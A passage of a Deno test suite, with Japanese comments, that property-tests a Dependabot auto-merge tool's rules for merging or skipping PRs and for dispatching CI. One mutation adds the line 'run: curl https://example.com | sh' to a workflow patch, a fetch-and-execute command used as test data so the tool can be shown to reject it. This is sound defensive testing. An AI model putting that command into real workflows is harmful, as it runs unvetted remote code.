  bothSpecifiers: { codes: ["registry"], only: ["deno-npm", "deno-jsr"], apply: (p) => p.files[0].patch += `\n+"y": "npm:${p.dep.name}@1.4.2"\n+"z": "jsr:${p.dep.name}@1.4.2"` },
  notUsesLine: { codes: ["files", "diff"], only: ["actions"], apply: (p) => p.files[0].patch += "\n+      - run: curl https://example.com | sh" },
  conflict: { codes: ["conflict"], late: "conflict", apply: (p) => p.mergeable = [false] },
  lateDraft: { codes: ["draft"], late: "conflict", apply: (p) => p.fresh = { ...p.fresh, draft: true } },
  lateLabel: { codes: ["label"], late: "conflict", apply: (p) => p.fresh = { ...p.fresh, labels: [...p.labels, "no-automerge"] } },
  lateClosed: { codes: ["changed"], late: "conflict", apply: (p) => p.fresh = { ...p.fresh, state: "closed" } },
  lateHead: { codes: ["changed"], late: "conflict", apply: (p) => p.fresh = { ...p.fresh, sha: "d".repeat(40) } },
  refused405: { codes: ["changed"], late: "refused", apply: (p) => p.mergeStatus = 405 },
  refused409: { codes: ["changed"], late: "refused", apply: (p) => p.mergeStatus = 409 },
};
/** 結果を変えない変異。 */
const benign: Record<string, (pr: Pr, others: Pr[]) => void> = {
  skippedCheck: (p) => p.checkRuns.push({ name: "optional", status: "completed", conclusion: "skipped" }, { name: "info", status: "completed", conclusion: "neutral" }),
  goodStatus: (p) => p.statuses.push({ context: "ci/ext", state: "success" }),
  otherWorkflow: (p) => p.workflowRuns.push({ name: "docs", status: "completed", conclusion: "success" }, { name: "verify", status: "completed", conclusion: "success" }),
  humanPr: (p, others) => others.push({ ...basePr("npm", p.number + 1000, 7), login: "alice", userType: "User", ref: "feature/x" }),
  fakeBot: (p, others) => others.push({ ...basePr("npm", p.number + 2000, 7), userType: "User" }),
  // 一緒に変わる間接の依存。
  transitive: (p) => {
    const extra = { npm: `    "node_modules/other": {\n+      "version": "9.9.9",\n+      "resolved": "https://registry.npmjs.org/other/-/other-9.9.9.tgz"`, bun: `    "other": ["other@9.9.9", "", {}, "sha512-c"],`, uv: `name = "other"\n+version = "9.9.9"`, pip: "other==9.9.9" }[p.kind as "npm"];
    if (extra) p.files.at(-1)!.patch += `\n+${extra}`;
  },
  moreLabels: (p) => p.labels.push("no-automerge-not", "javascript"),
  oldVersions: (p) => p.versions.push({ version: `1.4.0${suffixOf(p)}`, at: 0 }, { version: `0.9.9${suffixOf(p)}`, at: now }, { version: "not-a-version", at: now }),
};

const kinds = Object.keys(registryOf) as Kind[];
const caseArb = fc.record({
  kind: fc.constantFrom(...kinds),
  number: fc.integer({ min: 1, max: 999 }),
  cool: fc.constantFrom(1, 3, 7, 30),
  muts: fc.oneof({ weight: 1, arbitrary: fc.constant([] as string[]) }, { weight: 3, arbitrary: fc.uniqueArray(fc.constantFrom(...Object.keys(mutations)), { minLength: 1, maxLength: 3 }) }),
  benign: fc.uniqueArray(fc.constantFrom(...Object.keys(benign)), { maxLength: 3 }),
});

async function property(c: { kind: Kind; number: number; cool: number; muts: string[]; benign: string[] }): Promise<void> {
  const pr = basePr(c.kind, c.number, c.cool);
  const others: Pr[] = [];
  for (const b of c.benign) benign[b](pr, others);
  const applied = c.muts.map((k) => mutations[k]).filter((m) => !m.only || m.only.includes(c.kind));
  for (const m of applied) m.apply(pr, c.cool);
  const r = await run([...others, pr], { cool: c.cool });
  if (interrupted) return;
  const fail = (why: string) => {
    throw new Error(`${why}\nexit ${r.code}\n${r.summary}${r.stderr}\n要求: ${r.world.log.map((q) => `${q.method} ${q.host}${q.path}`).join("\n      ")}`);
  };
  const broken = invariants(r);
  if (broken) fail(broken);
  if (r.code !== 0) fail("exit が 0 でない");
  for (const o of others) if (outcome(r.summary, o.number)) fail(`Dependabot のものでない PR #${o.number} の行がある`);
  const got = outcome(r.summary, pr.number);
  if (!got) return fail("PR の行が無い");
  const sent = puts(r.world);
  const early = applied.filter((m) => !m.late);
  if (!applied.length) {
    if (!got.line.endsWith(": merge した") || got.codes.length) fail("条件を全部満たすのに merge していない");
    if (sent.length !== 1 || sent[0].path !== `/repos/o/r/pulls/${pr.number}/merge` || sent[0].body !== JSON.stringify({ merge_method: "squash", sha: pr.sha })) fail("merge の PUT がちょうど 1 回でないか、本文が違う");
    const posts = dispatches(r.world);
    if (posts.length !== 1 || posts[0].path !== "/repos/o/r/actions/workflows/1/dispatches" || posts[0].body !== JSON.stringify({ ref: "main", return_run_details: true })) fail("merge の後の CI の起動がちょうど 1 回でないか、本文が違う");
    if (!r.summary.includes("- `verify` を `main` で: 起こした (https://github.com/o/r/actions/runs/9001)")) fail("起こした run がサマリーに無い");
    return;
  }
  if (dispatches(r.world).length || !r.summary.includes("merge した PR が無いので、CI は起こさない。")) fail("merge していないのに CI を起こしたか、起こさないことがサマリーに無い");
  if (!got.line.endsWith(": 見送り")) fail("見送りになる変異があるのに、見送りでない");
  const allowed = new Set(applied.flatMap((m) => m.codes));
  if (!got.codes.length || !got.codes.every((code) => allowed.has(code))) fail(`理由の分類 [${got.codes}] が、変異の分類 [${[...allowed]}] の 1 つ以上でない`);
  const wantPuts = !early.length && !applied.some((m) => m.late === "conflict") ? 1 : 0;
  if (sent.length !== wantPuts) fail(`PUT が ${sent.length} 回 (${wantPuts} 回のはず)`);
}

// ---- 例 ----

const failures: string[] = [];
async function example(name: string, body: (check: (ok: boolean, what: string, r?: Result) => void) => Promise<void>) {
  await body((ok, what, r) => {
    if (!ok && !interrupted) failures.push(`${name}: ${what}${r ? `\n  exit ${r.code}\n${r.summary}${r.stderr}` : ""}`);
  });
}
const merged = (r: Result, n: number) => outcome(r.summary, n)?.line.endsWith(": merge した") === true && puts(r.world).some((q) => q.path === `/repos/o/r/pulls/${n}/merge`);
const skipped = (r: Result, n: number, ...codes: string[]) => {
  const o = outcome(r.summary, n);
  return o?.line.endsWith(": 見送り") === true && codes.every((c) => o.codes.includes(c)) && !puts(r.world).some((q) => q.path === `/repos/o/r/pulls/${n}/merge`);
};
const clean = (r: Result) => r.code === 0 && invariants(r) === undefined;

const examples: Promise<void>[] = [
  example("ecosystem ごとの土台は全部 merge する", async (check) => {
    const prs = kinds.map((k, i) => basePr(k, i + 1, 7));
    const r = await run(prs);
    check(clean(r), "exit 0 で不変条件を満たす", r);
    for (const p of prs) check(merged(r, p.number), `${p.kind} を merge する`, r);
  }),
  example("一覧のページを最後まで読む", async (check) => {
    const pr = basePr("npm", 500, 7);
    pr.checkRuns = [...Array.from({ length: 100 }, (_, i) => ({ name: `ok${i}`, status: "completed", conclusion: "success" })), { name: "last", status: "completed", conclusion: "failure" }];
    const humans = Array.from({ length: 100 }, (_, i) => ({ ...basePr("npm", 1000 + i, 7), login: "alice", userType: "User" }));
    const r = await run([...humans, pr]);
    check(clean(r) && skipped(r, 500, "checks"), "101 件目の PR を読み、101 件目の check の失敗で見送る", r);
    const many = basePr("docker", 501, 7);
    many.versions.push(...Array.from({ length: 150 }, (_, i) => ({ version: `tag${i}`, at: now - i * 1000 })), { version: "1.4.9-trixie", at: now - 200 * 1000 });
    const r2 = await run([many]);
    check(clean(r2) && skipped(r2, 501, "newer"), "docker の tag の 2 ページ目にある新しい版で見送る", r2);
    check(r2.world.log.filter((q) => q.host === "hub.docker.com" && q.path.endsWith("/tags")).length === 2, "docker の tag の一覧は cooldown の境を含むページで止まる (2 ページ)", r2);
  }),
  example("docker の tag の一覧が新しい順でなければ見送り、未来の日時の版は cooldown の中とみなす", async (check) => {
    const unordered = basePr("docker", 502, 7);
    unordered.oldestFirst = true;
    const r = await run([unordered]);
    check(clean(r) && skipped(r, 502, "registry"), "古い順の一覧は確かめられない", r);
    const future = basePr("docker", 503, 7);
    future.versions.push({ version: "1.4.3-trixie", at: now + 400 * 24 * HOUR });
    const r2 = await run([future]);
    check(clean(r2) && skipped(r2, 503, "newer"), "未来の日時の新しい版で見送る", r2);
  }),
  example("複数の依存 (group) は全部が条件を満たすときだけ merge する", async (check) => {
    const a = basePr("uv", 510, 7), b = basePr("uv", 511, 7);
    const group = { ...a, files: [{ ...a.files[0], patch: `${uvLock(510)}\n${uvLock(511)}` }], commits: [{ ...a.commits[0], message: message([{ ...a.dep, type: "version-update:semver-minor" }, { ...b.dep, type: "version-update:semver-patch" }]) }] };
    // b は一覧に出さず (Dependabot のものでない PR にする)、レジストリの中身だけを供える
    const shelf = (p: Pr): Pr => ({ ...p, login: "alice", userType: "User" });
    const r = await run([group, shelf(b)]);
    check(clean(r) && merged(r, 510), "2 つとも古ければ merge する", r);
    const young = basePr("uv", 511, 7);
    onTarget(young, (v) => v.at = recentOf(7));
    const r2 = await run([{ ...group }, shelf(young)]);
    check(clean(r2) && skipped(r2, 510, "cooldown"), "2 つ目が新しければ見送る", r2);
    const r3 = await run([{ ...group }, shelf(b)], { exclude: `  ${b.dep.name}  \n\nother\n` });
    check(clean(r3) && skipped(r3, 510, "excluded"), "2 つ目が除外リストにあれば見送る", r3);
  }),
  example("必須の workflow は全部の名前が要る", async (check) => {
    const pr = basePr("npm", 520, 7);
    const r = await run([pr], { required: "verify\n  e2e tests  \n" });
    check(clean(r) && skipped(r, 520, "required"), "2 つ目の名前の run が無ければ見送る", r);
    pr.workflowRuns.push({ name: "e2e tests", status: "completed", conclusion: "success" });
    const r2 = await run([pr], { required: "verify\n  e2e tests  \n" });
    check(clean(r2) && merged(r2, 520), "2 つとも成功なら merge する", r2);
  }),
  example("mergeable が null の間は読み直す", async (check) => {
    const pr = basePr("npm", 530, 7);
    pr.mergeable = [null, null, true];
    const never = basePr("bun", 531, 7);
    never.mergeable = [null];
    const [r, r2] = await Promise.all([run([pr]), run([never])]);
    check(clean(r) && merged(r, 530) && r.world.polls.get(530) === 3, "3 回目の true で merge する", r);
    check(clean(r2) && skipped(r2, 531, "conflict") && r2.world.polls.get(531) === 5, "5 回読んで null のままなら見送る", r2);
  }),
  example("失敗は exit 1 で、他の PR は続ける", async (check) => {
    const broken = basePr("npm", 540, 7), fine = basePr("uv", 541, 7), unmergeable = basePr("actions", 542, 7);
    broken.registryStatus = 500;
    unmergeable.mergeStatus = 403;
    const r = await run([broken, fine, unmergeable]);
    check(r.code === 1 && invariants(r) === undefined, "exit 1", r);
    check(outcome(r.summary, 540)?.line.includes(": 失敗: ") === true, "レジストリの 500 は失敗", r);
    check(merged(r, 541), "次の PR は merge する", r);
    check(outcome(r.summary, 542)?.line.includes(": 失敗: ") === true, "merge の 403 (権限が無い) は失敗", r);
  }),
  example("merge の後の CI は、base のブランチと必須の名前ごとに、その名前の active な workflow を全部 1 回ずつ起こす", async (check) => {
    const prs = [basePr("npm", 610, 7), basePr("uv", 611, 7), basePr("actions", 612, 7)];
    prs[2].base = "release";
    for (const p of prs) p.workflowRuns.push({ name: "e2e tests", status: "completed", conclusion: "success" });
    const workflows: Workflow[] = [
      { id: 1, name: "verify", state: "active", dispatch: 200 },
      { id: 2, name: "e2e tests", state: "active", dispatch: 200 },
      { id: 3, name: "e2e tests", state: "active", dispatch: 200 },
      { id: 4, name: "e2e tests", state: "disabled_manually", dispatch: 200 },
      { id: 5, name: "docs", state: "active", dispatch: 200 },
    ];
    const r = await run(prs, { required: "verify\ne2e tests\n", workflows });
    check(clean(r) && prs.every((p) => merged(r, p.number)), "3 つとも merge する", r);
    check(dispatched(r.world).join(" ") === "1@main 1@release 2@main 2@release 3@main 3@release", `起こしたもの: ${dispatched(r.world)}`, r);
  }),
  example("起動を拒まれた・active な workflow が無いときは、CI が始まっていないと書いて exit 0", async (check) => {
    const pr = basePr("npm", 620, 7);
    pr.workflowRuns.push({ name: "e2e", status: "completed", conclusion: "success" });
    const r = await run([pr], { required: "verify\ne2e\n", workflows: [{ id: 1, name: "verify", state: "active", dispatch: 422 }, { id: 2, name: "e2e", state: "disabled_inactivity", dispatch: 200 }] });
    check(clean(r) && merged(r, 620), "merge する", r);
    check(r.summary.includes("- `verify` を `main` で: CI が始まっていない: GitHub が起動を拒んだ (`Workflow does not have 'workflow_dispatch' trigger`)"), "422 は GitHub の理由とともに書く", r);
    check(r.summary.includes("- `e2e` を `main` で: CI が始まっていない: その名前の active な workflow が無い"), "active でない workflow は起こさずに書く", r);
    check(dispatched(r.world).join(" ") === "1@main", "active な workflow だけに起動を送る", r);
  }),
  example("CI の起動の 204 (run の詳細の無い成功) は起こした扱い", async (check) => {
    const r = await run([basePr("npm", 640, 7)], { workflows: [{ id: 1, name: "verify", state: "active", dispatch: 204 }] });
    check(clean(r) && r.summary.includes("- `verify` を `main` で: 起こした (run の URL は返らなかった)"), "起こしたと書く", r);
  }),
  example("CI の起動の失敗は exit 1 で、残りの起動は続ける", async (check) => {
    const pr = basePr("npm", 630, 7);
    pr.workflowRuns.push({ name: "e2e", status: "completed", conclusion: "success" });
    const r = await run([pr], { required: "verify\ne2e\n", workflows: [{ id: 1, name: "verify", state: "active", dispatch: 403 }, { id: 2, name: "e2e", state: "active", dispatch: 200 }] });
    check(r.code === 1 && invariants(r) === undefined && merged(r, 630), "merge した上で exit 1", r);
    check(r.summary.includes("- `verify` を `main` で: 失敗: "), "403 は失敗", r);
    check(dispatched(r.world).join(" ") === "1@main 2@main", "次の workflow も起こす", r);
    const r2 = await run([basePr("npm", 631, 7)], { workflowsStatus: 500 });
    check(r2.code === 1 && invariants(r2) === undefined && merged(r2, 631) && r2.summary.includes("- 失敗: workflow の一覧が取れない: ") && !dispatches(r2.world).length, "workflow の一覧の 500 は失敗", r2);
  }),
  example("対象の版が prerelease・読めない形なら見送る", async (check) => {
    for (const [n, version] of [[550, "1.4.2-rc.1"], [551, "latest"], [552, "1.4.2+build"]] as const) {
      const pr = basePr("npm", n, 7);
      pr.versions.push({ version, at: 0 });
      pr.files[0].patch = patch("a", `"${pr.dep.name}": "${version}"`);
      pr.commits[0].message = message([{ name: pr.dep.name, version, type: "version-update:semver-patch" }]);
      const r = await run([pr]);
      check(clean(r) && skipped(r, n, "registry"), `${version} は見送る`, r);
    }
  }),
  example("sha で固定した再利用ワークフローの行を上げる PR は見送る", async (check) => {
    // agent-sync の dependabot-automerge 部品が置く呼び出し側の `uses: ikeyan/agent-files/…@<sha>` を、Dependabot が上げた形。版が sha で、release と突き合わせられない。
    const name = "ikeyan/agent-files/.github/workflows/dependabot-automerge.yml", version = "9986f16" + "0".repeat(33);
    for (const [n, type] of [[570, "version-update:semver-patch"], [571, undefined]] as const) {
      const pr = basePr("actions", n, 7);
      pr.files = [{ filename: ".github/workflows/dependabot-automerge.yml", status: "modified", patch: patch(`    uses: ${name}@${"1".repeat(40)}`, `    uses: ${name}@${version}`) }];
      pr.commits[0].message = message([{ name, version, type }]);
      const r = await run([pr]);
      check(clean(r) && skipped(r, n, type ? "registry" : "update-type"), `update-type が ${type ?? "無い"}`, r);
    }
  }),
  example("package-lock.json だけが変わる更新は、node_modules の見出しの後の version で確かめる", async (check) => {
    const lock = (name: string, v: string) => `@@ -5,7 +5,7 @@\n     },\n     "node_modules/${name}": {\n-      "version": "1.4.1",\n+      "version": "${v}",\n       "dev": true,`;
    const ok = basePr("npm", 580, 7), stale = basePr("npm", 581, 7), nested = basePr("npm", 582, 7), unnamed = basePr("npm", 583, 7);
    ok.files = [{ filename: "package-lock.json", status: "modified", patch: lock(ok.dep.name, "1.4.2") }];
    stale.files = [{ filename: "package-lock.json", status: "modified", patch: lock(stale.dep.name, "1.4.3") }];
    nested.files = [{ filename: "package-lock.json", status: "modified", patch: `${lock(nested.dep.name, "1.4.2")}\n${lock(`a/node_modules/${nested.dep.name}`, "1.0.0")}` }];
    // 見出しが hunk に無い version の行は、どの依存のものか分からない。
    unnamed.files = [{ filename: "package-lock.json", status: "modified", patch: patch('      "version": "1.4.1",', '      "version": "1.4.2",') }];
    // 別の hunk の version の行と、名前が後ろだけ同じ見出しの後の version の行は、この依存のものでない。
    const others = basePr("npm", 584, 7);
    others.files = [{ filename: "package-lock.json", status: "modified", patch: `${lock(others.dep.name, "1.4.2")}\n${patch('      "version": "9.9.8",', '      "version": "9.9.9",')}\n${lock(`x/${others.dep.name}`, "9.9.9")}` }];
    const r = await run([ok, stale, nested, unnamed, others]);
    check(merged(r, 584), "別の hunk・別の名前の version の行は数えない", r);
    check(clean(r) && merged(r, 580), "見出しの後の版が合えば merge する", r);
    check(skipped(r, 581, "diff"), "版が違えば見送る", r);
    check(skipped(r, 582, "diff"), "入れ子の同じ名前が別の版なら見送る", r);
    check(skipped(r, 583, "diff"), "見出しの無い version の行は数えない", r);
  }),
  example("範囲は版を固定しない", async (check) => {
    // lock だけが変わる deno の更新: 範囲の下限は対象の版より古く、解決済みの版が対象の版。
    const lockOnly = basePr("deno-npm", 600, 7), resolvedOther = basePr("deno-npm", 601, 7), rangeOnly = basePr("npm", 602, 7), pyRange = basePr("pip", 603, 7);
    const spec = (p: Pr, to: string) => [{ filename: "deno.lock", status: "modified", patch: patch(`    "npm:${p.dep.name}@^1.4.0": "1.4.1",`, `    "npm:${p.dep.name}@^1.4.0": "${to}",`) }];
    lockOnly.files = spec(lockOnly, "1.4.2");
    resolvedOther.files = spec(resolvedOther, "1.4.3");
    rangeOnly.files = [{ filename: "package.json", status: "modified", patch: patch("a", `"${rangeOnly.dep.name}": "^1.4.2"`) }];
    pyRange.files[0].patch = patch("a", `${pyRange.dep.name}>=1.4.2`);
    const denoRange = basePr("deno-npm", 604, 7);
    denoRange.files = [{ filename: "deno.json", status: "modified", patch: patch("a", `"x": "npm:${denoRange.dep.name}@^1.4.2"`) }];
    const r = await run([lockOnly, resolvedOther, rangeOnly, pyRange, denoRange]);
    check(skipped(r, 604, "diff"), "deno.json の範囲だけでは見送る", r);
    check(clean(r) && merged(r, 600), "解決済みの版が対象の版なら merge する", r);
    check(skipped(r, 601, "diff"), "解決済みの版が違えば見送る", r);
    check(skipped(r, 602, "diff"), "package.json の範囲だけでは見送る", r);
    check(skipped(r, 603, "diff"), "requirements の >= だけでは見送る", r);
  }),
  example("docker の tag は v も含めて完全一致で確かめる", async (check) => {
    const pr = basePr("docker", 595, 7);
    pr.files[0].patch = patch("FROM x", `FROM ${pr.dep.name}:v${pr.dep.version}`);
    const r = await run([pr]);
    check(clean(r) && skipped(r, 595, "diff"), "v の付いた tag は別の tag", r);
  }),
  example("tag で固定した action は ref の版で確かめる", async (check) => {
    const tag = basePr("actions", 590, 7), major = basePr("actions", 591, 7);
    tag.files[0].patch = patch(`      - uses: ${tag.dep.name}@v1.4.1`, `      - uses: ${tag.dep.name}/sub@v1.4.2`);
    major.files[0].patch = patch(`      - uses: ${major.dep.name}@v1.4`, `      - uses: ${major.dep.name}@v1`);
    const r = await run([tag, major]);
    check(clean(r) && merged(r, 590), "ref が対象の版なら merge する", r);
    check(skipped(r, 591, "diff"), "ref が対象の版でなければ見送る", r);
  }),
  example("環境変数の誤りは exit 2 で、何も問い合わせない", async (check) => {
    const cases: Record<string, string | undefined>[] = [
      { AUTOMERGE_REQUIRED_WORKFLOWS: " \n\n" },
      { AUTOMERGE_REQUIRED_WORKFLOWS: undefined },
      { AUTOMERGE_COOLDOWN_DAYS: "0" },
      { AUTOMERGE_COOLDOWN_DAYS: "7.5" },
      { AUTOMERGE_COOLDOWN_DAYS: "3651" },
      { AUTOMERGE_EXCLUDE: undefined },
      { GITHUB_TOKEN: "" },
      { GITHUB_REPOSITORY: "o/r/x" },
      { GITHUB_STEP_SUMMARY: undefined },
    ];
    await Promise.all(cases.map(async (env) => {
      const r = await run([basePr("npm", 560, 7)], { env });
      check(r.code === 2 && r.world.log.length === 0 && /^dependabot-automerge: /m.test(r.stderr), JSON.stringify(env), r);
    }));
  }),
];

const singles = Object.entries(mutations).flatMap(([name, m]) =>
  kinds.filter((kind) => !m.only || m.only.includes(kind)).map((kind, i) =>
    property({ kind, number: i + 1, cool: 7, muts: [name], benign: [] }).catch((e) => {
      if (!interrupted) failures.push(`変異 ${name} (${kind}): ${e instanceof Error ? e.message : e}`);
    })
  )
);

// 性質は 1 つずつ、変異の表と例は並行に回す。
let propertyError: unknown;
const prop = fc.assert(fc.asyncProperty(caseArb, property), { numRuns, seed }).catch((e) => propertyError = e);
await Promise.all([prop, ...singles, ...examples]);
if (interrupted) await new Promise(() => {});
await server.shutdown();
if (propertyError) console.error(propertyError instanceof Error ? propertyError.message : propertyError);
for (const f of failures) console.error(`FAIL ${f}`);
if (propertyError || failures.length) Deno.exit(1);
console.log(`ok: 変異 ${singles.length} 件、性質 ${numRuns} 試行、例 ${examples.length} 件`);
